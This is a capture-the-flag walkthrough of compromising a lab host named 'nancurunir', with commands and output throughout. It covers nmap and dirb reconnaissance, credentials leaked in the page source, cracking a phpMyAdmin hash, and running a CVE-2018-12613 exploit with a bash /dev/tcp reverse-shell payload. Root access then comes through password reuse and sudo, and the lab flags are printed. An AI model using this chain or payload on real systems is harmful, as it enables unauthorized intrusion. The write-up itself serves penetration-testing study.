## Reconnaissance

### Network Scan
```bash
sudo nmap -sn 10.0.5.0/24 --dns-servers 10.0.5.2
```
- Found target: nancurinir.shire.org (10.0.5.28)

### Service Enumeration
```bash
sudo nmap -A 10.0.5.28 --dns-servers 10.0.5.22
```
**Results:**
- Port 80/tcp: Apache httpd 2.4.52 (Ubuntu)
- OS: Linux 4.15-5.19

### Directory Enumeration
```bash
dirb http://10.0.5.28
```
**Found:**
- `/phpmyadmin/` directory
- `/phpmyadmin/index.php`
- Various phpMyAdmin files

---

## Credential Discovery

Visited `http://10.0.5.28/` and inspected source code. Found credentials in image attributes:
```html

```

**Credentials:**
- Username: `gandalf`
- Password: `shallnotpass`

Logged into `http://10.0.5.28/phpmyadmin/index.php` successfully.

In phpMyAdmin, navigated to root user account and found password hash in authentication_string field:
```
*2B72E84F3B82A238A9987F7667588B3F8FF8BDC8
```

Cracked hash at CrackStation.net:
- **Cracked Password:** `gandalfthewhite`

---

## Exploitation

### Finding Exploit 50457

```bash
searchsploit -m 50457
```

**Exploit Details:**
- **ID:** 50457
- **Title:** phpMyAdmin 4.8.1 - Remote Code Execution (RCE)
- **CVE:** CVE-2018-12613
- **Type:** Path Traversal + RCE
- **File:** 50457.py

**Why I Used This Exploit:**
1. Target running phpMyAdmin 4.8.1 - exact version match
2. RCE capability for full system access
3. Had valid credentials (gandalf/shallnotpass) required for exploit
4. Verified exploit in Exploit-DB

### Executing the Exploit

**Terminal 1 - Setup Listener:**
```bash
nc -nlvp 4449
```

**Terminal 2 - Run Exploit:**
```bash
python3 50457.py 10.0.5.28 80 /phpmyadmin gandalf shallnotpass "bash -c 'exec bash -i &>/dev/tcp/10.0.17.94/4449<&1'"
```

**Result:** Received reverse shell connection as `www-data` user

```
connect to [10.0.17.94] from (UNKNOWN) [10.0.5.28] 49012
bash: cannot set terminal process group (781): Inappropriate ioctl for device
bash: no job control in this shell
www-data@nancurunir:/usr/share/phpmyadmin$
```

**Basic Shell Commands:**
```bash
whoami
# www-data

pwd
# /usr/share/phpmyadmin
```

---

## Privilege Escalation

### Switch to Gandalf User
```bash
su gandalf
Password: gandalfthewhite
```
**Result:** Successfully switched to gandalf user

### User Flag
```bash
cd /home/gandalf
cat user-flag.txt
```
**User Flag:** `82745644-c7f3-4250-acba-aa453abb2249`

### Escalate to Root
```bash
sudo su
Password: gandalfthewhite
```
**Result:** Root access obtained

```bash
whoami
# root
```

### Root Flag
```bash
cd /root
cat root-flag.txt
```
**Root Flag:** `22815793-a31c-42e5-ab46-a42241152c26`

---

## Attack Chain

```
nmap scan → dirb → credentials in HTML → phpMyAdmin login → 
hash extraction → CrackStation → searchsploit 50457 → 
RCE exploit → www-data shell → su gandalf → sudo su → root
```

---

## Flags

- **User Flag:** `82745644-c7f3-4250-acba-aa453abb2249`
- **Root Flag:** `22815793-a31c-42e5-ab46-a42241152c26`

---

## Vulnerabilities

1. **Credentials in HTML source code** - Password exposed in image attributes
2. **Outdated phpMyAdmin 4.8.1** - Vulnerable to CVE-2018-12613 (RCE)
3. **Password reuse** - Same password for database and system accounts
4. **Unrestricted sudo** - gandalf user can sudo to root with password only
